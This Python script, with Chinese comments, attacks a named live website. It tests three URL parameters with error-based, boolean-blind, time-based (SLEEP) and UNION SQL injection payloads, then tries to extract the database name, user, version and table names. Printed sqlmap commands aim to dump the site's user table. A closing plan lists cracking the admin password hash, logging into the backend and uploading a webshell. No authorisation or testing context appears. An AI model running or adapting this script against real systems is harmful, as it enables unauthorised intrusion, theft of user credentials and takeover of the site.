# -*- coding: utf-8 -*-
"""
SQL注入深度测试 - 针对发现的注入点
"""

import requests
import time
from urllib.parse import urljoin

target = "http://51cg1.com"
session = requests.Session()

print("="*80)
print("🔥 SQL INJECTION DEEP TEST")
print("="*80)
print()

# 发现的可能注入点
injection_points = [
    '/index.php?cid={}',
    '/index.php?p={}',
    '/archives/{}',
]

# ============================================================================
# 1. 确认SQL注入
# ============================================================================
print("[1] Confirming SQL Injection")
print("-"*80)

for point in injection_points:
    print(f"\nTesting: {point}")
    print("-"*40)
    
    # 测试1: 单引号
    try:
        url = urljoin(target, point.format("1'"))
        response = session.get(url, timeout=5)
        
        # 检查错误消息
        sql_errors = [
            'sql syntax',
            'mysql',
            'mysqli',
            'sqlstate',
            'warning',
            'error in your sql',
            'unclosed quotation',
            'quoted string not properly terminated',
        ]
        
        has_error = any(err in response.text.lower() for err in sql_errors)
        
        if has_error:
            print(f"   🔥 SQL ERROR DETECTED!")
            # 提取错误信息
            for line in response.text.split('\n'):
                if any(err in line.lower() for err in sql_errors):
                    print(f"   Error: {line.strip()[:200]}")
                    break
        else:
            print(f"   ⚠️ No obvious SQL error")
        
        # 测试2: 布尔盲注
        print(f"\n   [Boolean-based blind SQLi]")
        
        # True condition
        url_true = urljoin(target, point.format("1 AND 1=1"))
        response_true = session.get(url_true, timeout=5)
        len_true = len(response_true.text)
        
        # False condition
        url_false = urljoin(target, point.format("1 AND 1=2"))
        response_false = session.get(url_false, timeout=5)
        len_false = len(response_false.text)
        
        print(f"   True condition length: {len_true}")
        print(f"   False condition length: {len_false}")
        
        if abs(len_true - len_false) > 100:
            print(f"   🔥 BOOLEAN-BASED BLIND SQLi CONFIRMED!")
            print(f"   Difference: {abs(len_true - len_false)} bytes")
        else:
            print(f"   ❌ No significant difference")
        
        # 测试3: 时间盲注
        print(f"\n   [Time-based blind SQLi]")
        
        # Normal query
        start = time.time()
        url_normal = urljoin(target, point.format("1"))
        response = session.get(url_normal, timeout=10)
        normal_time = time.time() - start
        
        # Sleep query
        start = time.time()
        url_sleep = urljoin(target, point.format("1 AND SLEEP(5)"))
        response = session.get(url_sleep, timeout=15)
        sleep_time = time.time() - start
        
        print(f"   Normal query time: {normal_time:.2f}s")
        print(f"   Sleep query time: {sleep_time:.2f}s")
        
        if sleep_time - normal_time > 4:
            print(f"   🔥 TIME-BASED BLIND SQLi CONFIRMED!")
            print(f"   Delay: {sleep_time - normal_time:.2f}s")
        else:
            print(f"   ❌ No significant delay")
        
        # 测试4: UNION注入
        print(f"\n   [UNION-based SQLi]")
        
        # 测试列数
        for cols in range(1, 10):
            try:
                union_payload = f"1 UNION SELECT {','.join(['NULL']*cols)}--"
                url_union = urljoin(target, point.format(union_payload))
                response = session.get(url_union, timeout=5)
                
                if 'error' not in response.text.lower():
                    print(f"   ✅ {cols} columns detected")
                    
                    # 尝试获取数据库信息
                    info_payloads = [
                        f"1 UNION SELECT {','.join(['NULL']*(cols-1))},database()--",
                        f"1 UNION SELECT {','.join(['NULL']*(cols-1))},user()--",
                        f"1 UNION SELECT {','.join(['NULL']*(cols-1))},version()--",
                    ]
                    
                    for payload in info_payloads:
                        url_info = urljoin(target, point.format(payload))
                        response = session.get(url_info, timeout=5)
                        
                        # 检查是否有数据库信息
                        if any(keyword in response.text for keyword in ['mysql', 'root', 'typecho']):
                            print(f"   🔥 UNION injection successful!")
                            print(f"   Payload: {payload}")
                    
                    break
            except:
                pass
        
    except Exception as e:
        print(f"   Error: {e}")

# ============================================================================
# 2. 尝试提取数据
# ============================================================================
print("\n\n[2] Attempting Data Extraction")
print("-"*80)

# 如果确认了SQL注入，尝试提取数据
extraction_payloads = [
    # 获取数据库名
    ("Database name", "1 AND 1=2 UNION SELECT 1,database(),3,4,5--"),
    # 获取用户
    ("Current user", "1 AND 1=2 UNION SELECT 1,user(),3,4,5--"),
    # 获取版本
    ("MySQL version", "1 AND 1=2 UNION SELECT 1,version(),3,4,5--"),
    # 获取表名
    ("Table names", "1 AND 1=2 UNION SELECT 1,group_concat(table_name),3,4,5 FROM information_schema.tables WHERE table_schema=database()--"),
]

for desc, payload in extraction_payloads:
    print(f"\n[{desc}]")
    
    for point in injection_points[:1]:  # 只测试第一个点
        try:
            url = urljoin(target, point.format(payload))
            response = session.get(url, timeout=5)
            
            # 查找可能的数据泄露
            if any(keyword in response.text for keyword in ['typecho', 'mysql', 'root', 'admin']):
                print(f"   🔥 Possible data leak detected!")
                print(f"   Check response manually")
                
                # 保存响应
                with open(f"sqli_response_{desc.replace(' ', '_')}.html", "w", encoding="utf-8") as f:
                    f.write(response.text)
        
        except Exception as e:
            pass

# ============================================================================
# 3. 使用sqlmap自动化测试
# ============================================================================
print("\n\n[3] SQLMap Automation Suggestion")
print("-"*80)

print("""
如果手工测试确认了SQL注入，可以使用sqlmap自动化：

# 测试所有注入点
sqlmap -u "http://51cg1.com/index.php?cid=1" --batch --dbs

# 获取当前数据库
sqlmap -u "http://51cg1.com/index.php?cid=1" --batch --current-db

# 获取表
sqlmap -u "http://51cg1.com/index.php?cid=1" --batch -D typecho --tables

# 获取用户表数据
sqlmap -u "http://51cg1.com/index.php?cid=1" --batch -D typecho -T typecho_users --dump

# 如果成功，可以获取：
- 管理员用户名
- 密码hash
- 邮箱
- 其他敏感信息
""")

print("\n" + "="*80)
print("📊 SUMMARY")
print("="*80)
print("""
SQL注入测试完成！

如果发现SQL注入：
1. 使用sqlmap自动化提取数据
2. 获取管理员密码hash
3. 破解hash或直接修改密码
4. 登录后台
5. 上传webshell

如果没有发现SQL注入：
1. 继续测试其他参数
2. 测试POST参数
3. 测试Cookie注入
4. 测试Header注入
""")
print("="*80)
